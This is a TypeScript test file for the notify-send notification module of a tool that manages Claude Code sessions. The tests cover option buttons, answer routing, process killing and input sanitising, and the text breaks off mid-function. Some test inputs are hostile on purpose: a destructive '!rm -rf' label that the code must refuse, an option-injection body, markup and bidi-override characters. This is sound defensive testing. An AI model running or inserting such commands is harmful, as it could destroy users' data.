import { CHILD_ENV } from './as-linux.js';
import { afterEach } from 'node:test';
import { testOn } from './win32.js';
import assert from 'node:assert/strict';
import { writeExe } from './fake-exe.js';
import { EventEmitter } from 'node:events';
import { PassThrough } from 'node:stream';
import { appendFileSync, chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { spawn as spawnChild, type ChildProcess, type SpawnOptions } from 'node:child_process';
import { blockNotifier, type BlockNotifier, type NotifierDeps } from '../src/notify.js';
import { answerBlock, type AnswerFn, type DeliverFn } from '../src/lounge-reception.js';
import { LiveRooms } from '../src/live-api.js';
import { LiveSessions } from '../src/sessions.js';
import { DecisionBoard, answerSession } from '../src/session-decisions.js';
import { roomEventsFile, type Delivered } from '../src/room-open.js';
import { writeRoom } from '../src/rooms.js';
import type { Answer, AnswerResult } from '../src/answer.js';
import type { Block, RoomState } from '../src/room-state.js';
import type { HookLine } from '../src/events.js';
import { herdrSandbox, type HerdrSandbox } from './herdr-sandbox.js';

const test = testOn(import.meta.url);

const ROOT = fileURLToPath(new URL('../../', import.meta.url));
const FAKE_NOTIFY = join(ROOT, 'test', 'fixtures', 'fake-notify-send.mjs');
const SRC = join(ROOT, 'src', 'notify.ts');

const LONG = 'A very long option label that goes well past forty characters';
const question = (over: Partial<Block> = {}): Block => ({
  kind: 'question',
  tool: 'AskUserQuestion',
  detail: 'Which colour?',
  toolUseId: 'toolu_q1',
  questions: [{ question: 'Which colour?', options: [{ label: 'Green' }, { label: LONG }, { label: 'Blue' }, { label: 'Red' }] }],
  ...over,
});
const permission = (over: Partial<Block> = {}): Block => ({ kind: 'permission', tool: 'Bash', detail: 'npm test', toolUseId: 'toolu_p1', ...over });
const declared = (labels: string[], since = 2000, over: Partial<Block> = {}): Block => ({
  kind: 'question',
  tool: 'maitre status',
  detail: 'Ready to ship?',
  questions: [{ question: 'Ready to ship?', options: labels.map((label) => ({ label })) }],
  since,
  ...over,
});

interface Spawned {
  cmd: string;
  args: string[];
  opts: SpawnOptions;
  child: FakeChild;
}

class FakeChild extends EventEmitter {
  stdout = new PassThrough();
  killed = false;
  pid = 4242;
  signals: string[] = [];
  // A notify-send stuck in a call that SIGTERM does not end.
  ignoresTerm = false;
  private closed = false;
  kill(signal: string = 'SIGTERM'): boolean {
    this.signals.push(signal);
    this.killed = true;
    if (this.closed || (signal === 'SIGTERM' && this.ignoresTerm)) return true;
    this.closed = true;
    setImmediate(() => this.emit('close', null, signal));
    return true;
  }
  // What notify-send prints when a button is picked, then it exits.
  pick(action: string, code = 0): void {
    if (action !== '') this.stdout.write(`${action}\n`);
    this.stdout.end();
    setImmediate(() => this.emit('close', code, null));
  }
}

function spawnSpy() {
  const calls: Spawned[] = [];
  const spawn = ((cmd: string, args: string[], opts: SpawnOptions) => {
    const child = new FakeChild();
    calls.push({ cmd, args, opts, child });
    return child as unknown as ChildProcess;
  }) as unknown as NonNullable<NotifierDeps['spawn']>;
  return { calls, spawn };
}

const tick = () => new Promise((r) => setTimeout(r, 20));
const alive = (pid: number): boolean => {
  try {
    process.kill(pid, 0);
    return true;
  } catch {
    return false;
  }
};
async function until(cond: () => boolean, ms = 5_000): Promise<void> {
  const deadline = Date.now() + ms;
  while (!cond()) {
    if (Date.now() > deadline) throw new Error('timed out waiting');
    await tick();
  }
}

const notifiers: BlockNotifier[] = [];
const cleanups: (() => void)[] = [];
afterEach(() => {
  for (const n of notifiers.splice(0)) n.stop();
  for (const c of cleanups.splice(0)) c();
});

function make(over: Partial<NotifierDeps> = {}, env: NodeJS.ProcessEnv = { PATH: '/nonexistent', DISPLAY: ':99' }) {
  const s = spawnSpy();
  const answers: { room: string; body: unknown }[] = [];
  const sessionAnswers: { session: string; body: unknown }[] = [];
  const plain: { title: string; body: string }[] = [];
  const opened: NodeJS.ProcessEnv[] = [];
  const deps: NotifierDeps = {
    // notify-send's own behaviour; the other systems' branches have their own tests.
    platform: 'linux',
    spawn: s.spawn,
    actions: async () => true,
    displayEnv: async (e) => e,
    answer: async (room, body) => {
      answers.push({ room, body });
      return { ok: true, lines: [`${room}: answered "Green"`] };
    },
    answerSession: async (session, body) => {
      sessionAnswers.push({ session, body });
      return { ok: true, lines: ['answered'] };
    },
    plain: (title, body) => void plain.push({ title, body }),
    open: (e) => void opened.push(e),
    ...over,
  };
  const n = blockNotifier(env, deps);
  notifiers.push(n);
  return { n, calls: s.calls, answers, sessionAnswers, plain, opened };
}

const actionsOf = (args: string[]) => args.filter((a) => a.startsWith('--action='));

// --- what is shown

test('a single question notifies with at most 3 of its options, clipped labels, plus Open lounge', async () => {
  const { n, calls } = make();
  n.notifyBlock('blue-room', question(), true);
  await until(() => calls.length === 1);
  const { cmd, args } = calls[0]!;
  assert.equal(cmd, 'notify-send');
  assert.deepEqual(actionsOf(args), [
    '--action=o1=Green',
    `--action=o2=${LONG.slice(0, 39)}…`,
    '--action=o3=Blue',
    '--action=open=Open lounge',
  ]);
  assert.equal(args[0], '--app-name=maître');
  assert.deepEqual(args.slice(-4), ['--wait', '--', 'maître · blue-room', 'Which colour?']);
});

test('a permission, a multiSelect question, a multi question and maître\'s own note get only Open lounge', async () => {
  const { n, calls } = make();
  n.notifyBlock('a', permission(), true);
  n.notifyBlock('b', question({ toolUseId: 'toolu_ms', questions: [{ question: 'Which ones?', multiSelect: true, options: [{ label: 'X' }, { label: 'Y' }] }] }), true);
  n.notifyBlock('c', question({ toolUseId: 'toolu_mq', detail: 'Two questions', questions: [{ question: 'One?', options: [{ label: 'X' }] }, { question: 'Two?', options: [{ label: 'Y' }] }] }), true);
  const trust = "Trust this folder? Answer in the room's tab";
  n.notifyBlock('d', declared([], 3000, { detail: trust, questions: [{ question: trust, options: [] }], starting: true }), true);
  n.notifyBlock('e', question({ toolUseId: undefined }), true);
  await until(() => calls.length === 5);
  for (const c of calls) assert.deepEqual(actionsOf(c.args), ['--action=open=Open lounge'], c.args.join(' '));
  const bodies = calls.map((c) => c.args.at(-1));
  assert.deepEqual(bodies, ['npm test', 'Which ones?', 'Two questions', "Trust this folder? Answer in the room's tab", 'Which colour?']);
});

test("maître's folder-trust note offers Trust this folder and No, naming the folder; each sends its trust answer", async () => {
  const { n, calls, answers } = make();
  const text = "Trust this folder? Answer in the lounge or in the room's tab";
  const note = (since: number): Block => declared([], since, { detail: text, questions: [{ question: text, options: [] }], starting: true, trust: true, folder: '/w/proj/x' });
  n.notifyBlock('t', note(5000), true);
  n.notifyBlock('u', note(6000), true);
  n.notifyBlock('by-hand', note(7000), false);
  await until(() => calls.length === 3);
  const by = Object.fromEntries(calls.map((c) => [c.args.at(-2), c]));
  assert.deepEqual(actionsOf(by['maître · t']!.args), ['--action=trust=Trust this folder', '--action=no=No (Claude exits)', '--action=open=Open lounge']);
  assert.equal(by['maître · t']!.args.at(-1), 'Trust this folder? /w/proj/x');
  assert.deepEqual(actionsOf(by['maître · by-hand']!.args), ['--action=open=Open lounge']);
  by['maître · t']!.child.pick('trust');
  by['maître · u']!.child.pick('no');
  await until(() => answers.length === 2);
  assert.deepEqual(
    answers.sort((a, b) => a.room.localeCompare(b.room)),
    [
      { room: 't', body: { blockSince: 5000, trust: 'yes' } },
      { room: 'u', body: { blockSince: 6000, trust: 'no' } },
    ],
  );
});

test('a room maître did not open (run by hand) gets only Open lounge, from its state as the lounge sends it', async () => {
  const { n, calls } = make();
  // Past its start grace, a room with no record comes with kind scratch.
  const state = (room: string, block: Block, registered?: true): RoomState =>
    ({ room, session: 's', model: 'sonnet', state: 'blocked', since: 1, updatedAt: 1, task: '', steps: [], subagents: [], block, kind: 'scratch', ...(registered ? { registered } : {}) }) as RoomState;
  n.roomUpdate(state('by-hand', question()));
  n.roomUpdate(state('by-hand-too', declared(['Ship it'], 2000)));
  n.roomUpdate(state('opened', question({ toolUseId: 'toolu_opened' }), true));
  await until(() => calls.length === 3);
  const by = Object.fromEntries(calls.map((c) => [c.args.at(-2), actionsOf(c.args)]));
  assert.deepEqual(by['maître · by-hand'], ['--action=open=Open lounge']);
  assert.deepEqual(by['maître · by-hand-too'], ['--action=open=Open lounge']);
  assert.equal(by['maître · opened']!.length, 4);
});

test('options whose buttons would read the same once clipped are not offered; the others are', async () => {
  const { n, calls, answers } = make();
  const same = 'Deploy to the production cluster in the ';
  n.notifyBlock('p', question({ questions: [{ question: 'Where?', options: [{ label: `${same}east` }, { label: 'Staging' }, { label: `${same}west` }, { label: 'Nowhere' }] }] }), true);
  await until(() => calls.length === 1);
  assert.deepEqual(actionsOf(calls[0]!.args), ['--action=o2=Staging', '--action=o4=Nowhere', '--action=open=Open lounge']);
  calls[0]!.child.pick('o4');
  await until(() => answers.length === 1);
  assert.deepEqual(answers[0], { room: 'p', body: { toolUseId: 'toolu_q1', choice: 'Nowhere' } });
});

test('a block the lounge marks hidden (hidden or bidi characters) gets only Open lounge', async () => {
  const { n, calls } = make();
  n.notifyBlock('p', question({ hidden: true }), true);
  n.notifyBlock('q', declared(['Ship it', 'Wait'], 2000, { hidden: true }), true);
  await until(() => calls.length === 2);
  for (const c of calls) assert.deepEqual(actionsOf(c.args), ['--action=open=Open lounge']);
});

test("a declared block offers only the labels the answer route would deliver, keyed to the exact label", async () => {
  const { n, calls, answers } = make();
  n.notifyBlock('p', declared(['/clear', 'Wa​it', '!rm -rf', ' #note', 'Ship it', 'x'.repeat(201), 'Hold', 'Later', 'Never']), true);
  await until(() => calls.length === 1);
  assert.deepEqual(actionsOf(calls[0]!.args), ['--action=o5=Ship it', '--action=o7=Hold', '--action=o8=Later', '--action=open=Open lounge']);
  calls[0]!.child.pick('o7');
  await until(() => answers.length === 1);
  assert.deepEqual(answers[0], { room: 'p', body: { blockSince: 2000, choice: 'Hold' } });
});

test('an answered declared block is not notified', async () => {
  const { n, calls } = make();
  n.notifyBlock('p', declared(['Ship it'], 2000, { answered: true }), true);
  await tick();
  await tick();
  assert.equal(calls.length, 0);
});

test('outside text in the body is filtered, flattened, clipped to 200 and never markup; a dash body stays a body', async () => {
  const { n, calls } = make();
  const text = `-u critical <b>bold</b> & ‮evil\nnext ${'y'.repeat(300)}`;
  n.notifyBlock('p', permission({ detail: text }), true);
  await until(() => calls.length === 1);
  const body = calls[0]!.args.at(-1)!;
  assert.ok(body.startsWith('-u critical &lt;b&gt;bold&lt;/b&gt; &amp; ?evil next y'), body);
  assert.ok(!/[‮\n<>]/.test(body));
  assert.equal(calls[0]!.args.at(-3), '--');
  assert.ok(body.replace(/&lt;|&gt;|&amp;/g, '.').length <= 200);
});

// --- what a pick does

test('the chosen key answers the hook question through the shared path with the exact label, then a plain notice', async () => {
  const { n, calls, answers, plain } = make();
  n.notifyBlock('blue-room', question(), true);
  await until(() => calls.length === 1);
  calls[0]!.child.pick('o2');
  await until(() => plain.length === 1);
  assert.deepEqual(answers, [{ room: 'blue-room', body: { toolUseId: 'toolu_q1', choice: LONG } }]);
  assert.deepEqual(plain, [{ title: 'maître · blue-room', body: 'answered' }]);
});

test('a refused pick says why in a plain notice, and never echoes a label', async () => {
  const { n, calls, plain } = make({ answer: async () => ({ status: 409, error: 'the room moved on; look again' }) });
  n.notifyBlock('p', question(), true);
  await until(() => calls.length === 1);
  calls[0]!.child.pick('o1');
  await until(() => plain.length === 1);
  assert.deepEqual(plain, [{ title: 'maître · p', body: 'the room moved on; look again' }]);
});

test('Open lounge opens the lounge; a dismissal, a timeout or an unknown key does nothing', async () => {
  const { n, calls, answers, plain, opened } = make();
  n.notifyBlock('a', question({ toolUseId: 't1' }), true);
  n.notifyBlock('b', question({ toolUseId: 't2' }), true);
  n.notifyBlock('c', question({ toolUseId: 't3' }), true);
  await until(() => calls.length === 3);
  calls[0]!.child.pick('open');
  calls[1]!.child.pick('');
  calls[2]!.child.pick('o9');
  await n.idle();
  assert.equal(opened.length, 1);
  assert.deepEqual(answers, []);
  assert.deepEqual(plain, []);
});

test('only a line that is a key the notification offered counts; any other output is ignored', async () => {
  const { n, calls, answers, opened } = make();
  n.notifyBlock('a', question({ toolUseId: 't1' }), true);
  n.notifyBlock('b', question({ toolUseId: 't2' }), true);
  n.notifyBlock('c', question({ toolUseId: 't3' }), true);
  await until(() => calls.length === 3);
  calls[0]!.child.pick('GLib-WARNING: something odd\n  \no9\nopen-lounge\n o3 \nopen\no1');
  calls[1]!.child.pick('(notify-send:123): warning\nopen\no2');
  calls[2]!.child.pick('noise only\n0\n1');
  await n.idle();
  assert.deepEqual(answers, [{ room: 'a', body: { toolUseId: 't1', choice: 'Blue' } }]);
  assert.equal(opened.length, 1);
});

test('the room name in the title is filtered and escaped like the body', async () => {
  const { n, calls, plain } = make();
  n.notifyBlock('<b>x</b>&\u202ey\nz', question(), true);
  await until(() => calls.length === 1);
  assert.equal(calls[0]!.args.at(-2), 'maître · &lt;b&gt;x&lt;/b&gt;&amp;?y z');
  calls[0]!.child.pick('o1');
  await until(() => plain.length === 1);
  assert.equal(plain[0]!.title, 'maître · &lt;b&gt;x&lt;/b&gt;&amp;?y z');
});

// --- the --action probe

test('a positive --action probe is kept; a failed one is asked again after 5 minutes, not before', async () => {
  let now = 1_000_000;
  const replies = [false, false, true, false];
  let probes = 0;
  const { n, calls, plain } = make({ now: () => now, actions: async () => replies[probes++]! });
  n.notifyBlock('p', question({ toolUseId: 't1' }), true);
  await until(() => plain.length === 1);
  now += 4 * 60_000;
  n.notifyBlock('p', question({ toolUseId: 't2' }), true);
  await until(() => plain.length === 2);
  assert.equal(probes, 1, 'not asked again within 5 minutes');
  now += 60_000;
  n.notifyBlock('p', question({ toolUseId: 't3' }), true);
  await until(() => plain.length === 3);
  assert.equal(probes, 2);
  now += 5 * 60_000;
  n.notifyBlock('p', question({ toolUseId: 't4' }), true);
  await until(() => calls.length === 1);
  assert.equal(probes, 3);
  now += 60 * 60_000;
  n.notifyBlock('p', question({ toolUseId: 't5' }), true);
  await until(() => calls.length === 2);
  assert.equal(probes, 3, 'a yes is never asked again');
});

// --- once per block

test('the same block is notified once; another block of the same room is notified', async () => {
  const { n, calls } = make();
  n.notifyBlock('p', question(), true);
  n.notifyBlock('p', question(), true);
  n.notifyBlock('p', declared(['Ship it'], 2000), true);
  n.notifyBlock('p', declared(['Ship it'], 2000), true);
  n.notifyBlock('q', question(), true);
  await until(() => calls.length === 3);
  await tick();
  assert.equal(calls.length, 3);
  n.notifyBlock('p', question({ toolUseId: 'toolu_q2' }), true);
  await until(() => calls.length === 4);
});

// --- spawn

test('the spawn is asynchronous, argv only, no shell, with the Claude Code markers stripped', async () => {
  const env = { PATH: '/nonexistent', DISPLAY: ':99', CLAUDECODE: '1', CLAUDE_CODE_SESSION_ID: 'abc', DBUS_SESSION_BUS_ADDRESS: 'unix:path=/run/bus' };
  const { n, calls } = make({}, env);
  const ret = n.notifyBlock('p', question(), true);
  assert.equal(ret, undefined);
  assert.equal(calls.length, 0, 'nothing is spawned before notifyBlock returns');
  await until(() => calls.length === 1);
  const { opts, args } = calls[0]!;
  assert.ok(Array.isArray(args));
  assert.ok(!opts.shell, 'no shell');
  assert.equal(opts.env?.CLAUDECODE, undefined);
  assert.equal(opts.env?.CLAUDE_CODE_SESSION_ID, undefined);
  assert.equal(opts.env?.DBUS_SESSION_BUS_ADDRESS, 'unix:path=/run/bus');
  const src = readFileSync(SRC, 'utf8');
  assert.ok(!/spawnSync|execSync|execFileSync|notifyDesktop|shell:\s*true/.test(src), 'notify.ts never runs anything synchronously or through a shell');
});

test('a notification still waiting is killed after the wait limit, and every one is killed on stop', async () => {
  const { n, calls } = make({ waitMs: 50 });
  n.notifyBlock('a', question({ toolUseId: 't1' }), true);
  await until(() => calls.length === 1);
  await until(() => calls[0]!.child.killed);
  const slow = make({ waitMs: 60_000 });
  slow.n.notifyBlock('b', question({ toolUseId: 't2' }), true);
  await until(() => slow.calls.length === 1);
  slow.n.stop();
  assert.ok(slow.calls[0]!.child.killed);
  slow.n.notifyBlock('c', question({ toolUseId: 't3' }), true);
  await tick();
  assert.equal(slow.calls.length, 1, 'nothing is notified after stop');
});

test('a notify-send that ignores SIGTERM gets SIGKILL after the grace, on the wait limit and on stop', async () => {
  const { n, calls } = make({ waitMs: 30, killMs: 80 });
  n.notifyBlock('a', question({ toolUseId: 't1' }), true);
  await until(() => calls.length === 1);
  calls[0]!.child.ignoresTerm = true;
  await until(() => calls[0]!.child.signals.length === 1);
  assert.deepEqual(calls[0]!.child.signals, ['SIGTERM']);
  await until(() => calls[0]!.child.signals.length === 2);
  assert.deepEqual(calls[0]!.child.signals, ['SIGTERM', 'SIGKILL']);
  await n.idle();

  const s = make({ killMs: 80 });
  s.n.notifyBlock('b', question({ toolUseId: 't2' }), true);
  s.n.notifyBlock('c', question({ toolUseId: 't3' }), true);
  await until(() => s.calls.length === 2);
  s.calls[0]!.child.ignoresTerm = true;
  s.n.stop();
  await s.n.idle();
  assert.deepEqual(s.calls[0]!.child.signals, ['SIGTERM', 'SIGKILL']);
  assert.deepEqual(s.calls[1]!.child.signals, ['SIGTERM'], 'one that ends on SIGTERM gets no SIGKILL');
});

// --- the real notify-send double

function fakeNotifyBin(): { dir: string; log: string; env: (extra?: Record<string, string>) => NodeJS.ProcessEnv; calls: () => string[][] } {
  const dir = mkdtempSync(join(tmpdir(), 'maitre-notify-'));
  const bin = join(dir, 'bin');
  mkdirSync(bin);
  writeExe(join(bin, 'notify-send'), `#!/bin/sh\nexec "${process.execPath}" "${FAKE_NOTIFY}" "$@"\n`);
  const log = join(dir, 'notify.log');
  cleanups.push(() => rmSync(dir, { recursive: true, force: true }));
  return {
    dir,
    log,
    env: (extra = {}) => ({ PATH: bin, DISPLAY: ':99', FAKE_NOTIFY_LOG: log, ...extra }),
    calls: () => (existsSync(log) ? readFileSync(log, 'utf8').trim().split('\n').filter((l) => l !== '').map((l) => JSON.parse(l) as string[]) : []),
  };
}

test('with a real notify-send double, the action it prints after a delay answers the block', async () => {
  const fb = fakeNotifyBin();
  const answers: unknown[] = [];
  const n = blockNotifier(fb.env({ FAKE_NOTIFY_ACTION: 'o3', FAKE_NOTIFY_DELAY_MS: '150' }), {
    platform: 'linux',
    open: () => {},
    answer: async (room, body) => {
      answers.push({ room, body });
      return { ok: true, lines: ['x'] };
    },
  });
  notifiers.push(n);
  n.notifyBlock('p', question(), true);
  await until(() => answers.length === 1);
  await n.idle();
  assert.deepEqual(answers, [{ room: 'p', body: { toolUseId: 'toolu_q1', choice: 'Blue' } }]);
  const [shown, notice] = fb.calls();
  assert.ok(shown!.includes('--action=o3=Blue') && shown!.includes('--wait'));
  assert.deepEqual(notice, ['--app-name=maître', '--', 'maître · p', 'answered']);
});

test('a notify-send whose --help has no --action falls back to the plain notification, detected once', async () => {
  const fb = fakeNotifyBin();
  const helps = join(fb.dir, 'help-count');
  const n = blockNotifier(fb.env({ FAKE_NOTIFY_HELP: 'plain', FAKE_NOTIFY_HELP_LOG: helps, FAKE_NOTIFY_ACTION: 'o1' }), { platform: 'linux', open: () => {}, answer: async () => assert.fail('nothing to answer') });
  notifiers.push(n);
  n.notifyBlock('p', question(), true);
  n.notifyBlock('q', permission(), true);
  await until(() => fb.calls().length === 2);
  await n.idle();
  for (const c of fb.calls()) assert.deepEqual(actionsOf(c), [], c.join(' '));
  assert.deepEqual(fb.calls().map((c) => c.slice(-2)).sort(), [['maître · p', 'Which colour?'], ['maître · q', 'npm test']]);
  assert.equal(readFileSync(helps, 'utf8'), 'help\n');
});

test('a --help that times out gets the plain notification, and is asked again after 5 minutes', async () => {
  const fb = fakeNotifyBin();
  const helps = join(fb.dir, 'help-count');
  let now = 1_000_000;
  const n = blockNotifier(fb.env({ FAKE_NOTIFY_HELP: 'hang', FAKE_NOTIFY_HELP_LOG: helps }), { platform: 'linux', open: () => {}, now: () => now, helpMs: 3_000, answer: async () => assert.fail('nothing to answer') });
  notifiers.push(n);
  n.notifyBlock('p', question({ toolUseId: 't1' }), true);
  // The fake has to log its --help before helpMs kills it, so helpMs is generous and every wait outlasts it.
  await until(() => fb.calls().length === 1, 30_000);
  await n.idle();
  assert.deepEqual(actionsOf(fb.calls()[0]!), []);
  n.notifyBlock('p', question({ toolUseId: 't2' }), true);
  await until(() => fb.calls().length === 2);
  assert.equal(readFileSync(helps, 'utf8'), 'help\n');
  now += 5 * 60_000;
  n.notifyBlock('p', question({ toolUseId: 't3' }), true);
  await until(() => fb.calls().length === 3, 30_000);
  await n.idle();
  assert.equal(readFileSync(helps, 'utf8'), 'help\nhelp\n');
});

test('a notify-send that refuses --action (an error exit, nothing printed) falls back to the plain notification', async () => {
  const fb = fakeNotifyBin();
  const n = blockNotifier(fb.env({ FAKE_NOTIFY_EXIT: '1' }), { platform: 'linux', open: () => {}, answer: async () => assert.fail('nothing to answer') });
  notifiers.push(n);
  n.notifyBlock('p', question(), true);
  await until(() => fb.calls().length === 2);
  await n.idle();
  const [first, second] = fb.calls();
  assert.ok(actionsOf(first!).length > 0);
  assert.deepEqual(second, ['--app-name=maître', '--', 'maître · p', 'Which colour?']);
});

test('a notify-send that never returns is killed when the notifier stops, even one that ignores SIGTERM', async () => {
  for (const ignore of ['0', '1']) {
    const fb = fakeNotifyBin();
    const pids = join(fb.dir, 'pids');
    const n = blockNotifier(fb.env({ FAKE_NOTIFY_HANG: '1', FAKE_NOTIFY_IGNORE_TERM: ignore, FAKE_NOTIFY_PIDS: pids }), { platform: 'linux', open: () => {}, killMs: 200, answer: async () => assert.fail('nothing to answer') });
    notifiers.push(n);
    n.notifyBlock('p', question(), true);
    await until(() => existsSync(pids) && readFileSync(pids, 'utf8').trim() !== '');
    // The fake is ready for signals once it has written its pid.
    await new Promise((r) => setTimeout(r, 100));
    const pid = Number(readFileSync(pids, 'utf8').trim());
    n.stop();
    await n.idle();
    assert.ok(!alive(pid), `ignore=${ignore}`);
  }
});

// --- the shared answer path, and what the lounge sees

let sb: HerdrSandbox | undefined;
afterEach(() => {
  sb?.restore();
  sb = undefined;
});

const ANSWER_ID = 'toolu_01Answer';

function roomFixture(room = 'p'): void {
  writeRoom({ room, kind: 'scratch', dir: `/tmp/${room}`, model: 'sonnet', taskType: 'simple', createdAt: 1, herdr: { session: 'maitre-test', workspaceId: 'w1', paneId: 'p1' } });
}

function lines(room: string, ...ls: Record<string, unknown>[]): HookLine[] {
  const out = ls.map((l, i) => ({ v: 1, ts: 1000 + i, room, session: 's1', ...l }) as HookLine);
  const file = roomEventsFile(room);
  mkdirSync(dirname(file), { recursive: true });
  appendFileSync(file, out.map((l) => JSON.stringify(l) + '\n').join(''));
  return out;
}

const Q_INPUT = { questions: [{ question: 'Which colour?', options: [{ label: 'Green' }, { label: 'Blue' }] }] };
const hookQuestion = (room: string, id = ANSWER_ID) =>
  lines(room, { event: 'SessionStart' }, { event: 'PreToolUse', tool: 'AskUserQuestion', tool_use_id: id, input: Q_INPUT }, { event: 'PermissionRequest', tool: 'AskUserQuestion', input: Q_INPUT });

function fnsSpy() {
  const answered: { room: string; answer: Answer }[] = [];
  const delivered: { room: string; text: string }[] = [];
  const answer: AnswerFn = async (room, a): Promise<AnswerResult> => {
    answered.push({ room, answer: a });
    appendFileSync(roomEventsFile(room), JSON.stringify({ v: 1, ts: 5000, room, session: 's1', event: 'MaitreAnswered', tool_use_id: a.toolUseId, kind: 'question', choice: a.choice }) + '\n');
    return { ok: true, lines: [`${room}: answered "${a.choice}"`] };
  };
  const deliver: DeliverFn = async (room, text, _env, opts): Promise<Delivered> => {
    delivered.push({ room, text });
    opts.typed?.();
    return { result: 'delivered', busy: false };
  };
  return { answered, delivered, fns: { answer, deliver } };
}

test('a hook question answered in the panel first refuses the notification pick, and the reverse', async () => {
  sb = herdrSandbox();
  roomFixture('p');
  roomFixture('q');
  hookQuestion('p');
  hookQuestion('q', 'toolu_02');
  const spy = fnsSpy();
  const env = process.env;
  const { n, calls, plain } = make({ answer: (room, body) => answerBlock(room, body, env, spy.fns) });

  // The panel first, then the notification for the same block.
  n.notifyBlock('p', question({ toolUseId: ANSWER_ID, questions: Q_INPUT.questions }), true);
  await until(() => calls.length === 1);
  assert.deepEqual(await answerBlock('p', { toolUseId: ANSWER_ID, choice: 'Green' }, env, spy.fns), { ok: true, lines: ['p: answered "Green"'] });
  calls[0]!.child.pick('o2');
  await until(() => plain.length === 1);
  assert.deepEqual(plain[0], { title: 'maître · p', body: 'the room moved on; look again' });

  // The notification first, then the panel.
  n.notifyBlock('q', question({ toolUseId: 'toolu_02', questions: Q_INPUT.questions }), true);
  await until(() => calls.length === 2);
  calls[1]!.child.pick('o1');
  await until(() => plain.length === 2);
  assert.deepEqual(plain[1], { title: 'maître · q', body: 'answered' });
  assert.deepEqual(await answerBlock('q', { toolUseId: 'toolu_02', choice: 'Blue' }, env, spy.fns), { status: 409, error: 'the room moved on; look again' });
  assert.deepEqual(spy.answered.map((a) => [a.room, a.answer.choice]), [['p', 'Green'], ['q', 'Green']]);
});

test('a declared block answered in the panel first refuses the notification pick, and the reverse', async () => {
  sb = herdrSandbox();
  roomFixture('p');
  roomFixture('q');
  for (const room of ['p', 'q']) lines(room, { event: 'SessionStart' }, { event: 'Stop' }, { event: 'MaitreStatus', status: 'blocked', text: 'Ready to ship?', options: ['Ship it', 'Wait'], session: '', ts: 2000 });
  const spy = fnsSpy();
  const env = process.env;
  const { n, calls, plain } = make({ answer: (room, body) => answerBlock(room, body, env, spy.fns) });

  n.notifyBlock('p', declared(['Ship it', 'Wait'], 2000), true);
  await until(() => calls.length === 1);
  const first = await answerBlock('p', { blockSince: 2000, choice: 'Wait' }, env, spy.fns);
  assert.ok('ok' in first && first.ok, JSON.stringify(first));
  calls[0]!.child.pick('o1');
  await until(() => plain.length === 1);
  assert.deepEqual(plain[0], { title: 'maître · p', body: 'already sent' });

  n.notifyBlock('q', declared(['Ship it', 'Wait'], 2000), true);
  await until(() => calls.length === 2);
  calls[1]!.child.pick('o1');
  await until(() => plain.length === 2);
  assert.equal(plain[1]!.body, 'answered');
  const second = await answerBlock('q', { blockSince: 2000, choice: 'Wait' }, env, spy.fns);
  assert.ok('ok' in second && !second.ok && second.lines[0] === 'already sent', JSON.stringify(second));
  assert.deepEqual(spy.delivered, [{ room: 'p', text: 'Wait' }, { room: 'q', text: 'Ship it' }]);
});

test('watching the lounge: blocks there at the start are never notified, a new block is, once', async () => {
  sb = herdrSandbox();
  const live = new LiveRooms(process.env, { warn: () => {} });
  for (const l of hookQuestion('old')) live.apply(l);
  const { n, calls } = make();
  n.watch(live);
  let oldSent = 0;
  live.on((r) => void (r.room === 'old' && r.state === 'blocked' && r.block !== undefined && oldSent++));
  // Its record arriving re-sends the old room, old block and all.
  roomFixture('old');
  live.refresh();
  assert.ok(oldSent >= 1);
  for (const l of hookQuestion('new', 'toolu_new')) live.apply(l);
  roomFixture('new');
  live.refresh();
  await until(() => calls.length >= 1);
  await tick();
  assert.equal(calls.length, 1);
  assert.equal(calls[0]!.args.at(-2), 'maître · new');
});

test('a block of a room still starting (no record, no kind yet) waits: notified once its record lands, with its buttons', async () => {
  sb = herdrSandbox();
  let clock = 1_010;
  const live = new LiveRooms(process.env, { warn: () => {}, now: () => clock });
  const { n, calls } = make();
  n.watch(live);
  for (const l of hookQuestion('fresh')) live.apply(l);
  live.refresh();
  await tick();
  assert.equal(calls.length, 0, 'not while maître may still be writing its record');
  clock += 2_000;
  roomFixture('fresh');
  live.refresh();
  await until(() => calls.length === 1);
  assert.deepEqual(actionsOf(calls[0]!.args), ['--action=o1=Green', '--action=o2=Blue', '--action=open=Open lounge']);
  live.refresh();
  for (const l of lines('fresh', { event: 'Notification', message: 'still waiting' })) live.apply(l);
  await tick();
  assert.equal(calls.length, 1, 'never twice');
});

test('a block of a reopened room, while its old closed record is still on disk, waits for the new record', async () => {
  sb = herdrSandbox();
  let clock = 1_010;
  const live = new LiveRooms(process.env, { warn: () => {}, now: () => clock });
  writeRoom({ room: 'again', kind: 'scratch', dir: '/tmp/again', model: 'sonnet', taskType: 'simple', createdAt: 1, closedAt: 500, closedBy: 'janitor', herdr: { session: 'maitre-test', workspaceId: 'w0', paneId: 'p0' } });
  const { n, calls } = make();
  n.watch(live);
  for (const l of hookQuestion('again')) live.apply(l);
  live.refresh();
  await tick();
  assert.equal(calls.length, 0, 'the closed record is not this opening');
  clock += 2_000;
  roomFixture('again');
  live.refresh();
  await until(() => calls.length === 1);
  assert.deepEqual(actionsOf(calls[0]!.args), ['--action=o1=Green', '--action=o2=Blue', '--action=open=Open lounge']);
  live.refresh();
  await tick();
  assert.equal(calls.length, 1);
});

test('a block of a room that never gets a record is notified once its start grace ends, with Open lounge only', async () => {
  sb = herdrSandbox();
  let clock = 1_010;
  const live = new LiveRooms(process.env, { warn: () => {}, now: () => clock });
  const { n, calls } = make();
  n.watch(live);
  for (const l of hookQuestion('by-hand')) live.apply(l);
  live.refresh();
  await tick();
  assert.equal(calls.length, 0);
  clock = 1_000 + 10_000;
  live.refresh();
  await until(() => calls.length === 1);
  assert.deepEqual(actionsOf(calls[0]!.args), ['--action=open=Open lounge']);
  live.refresh();
  await tick();
  assert.equal(calls.length, 1, 'never twice');
});

// --- the lounge service itself

const MAITRE = join(ROOT, 'bin', 'maitre');

function blockedLines(room: string, id: string, ts: number): string {
  return [
    { event: 'SessionStart' },
    { event: 'PreToolUse', tool: 'AskUserQuestion', tool_use_id: id, input: Q_INPUT },
    { event: 'PermissionRequest', tool: 'AskUserQuestion', input: Q_INPUT },
  ]
    .map((l, i) => JSON.stringify({ v: 1, ts: ts + i, room, session: `s-${room}`, ...l }) + '\n')
    .join('');
}

function writeLines(home: string, room: string, text: string): void {
  const file = roomEventsFile(room, { MAITRE_HOME: home });
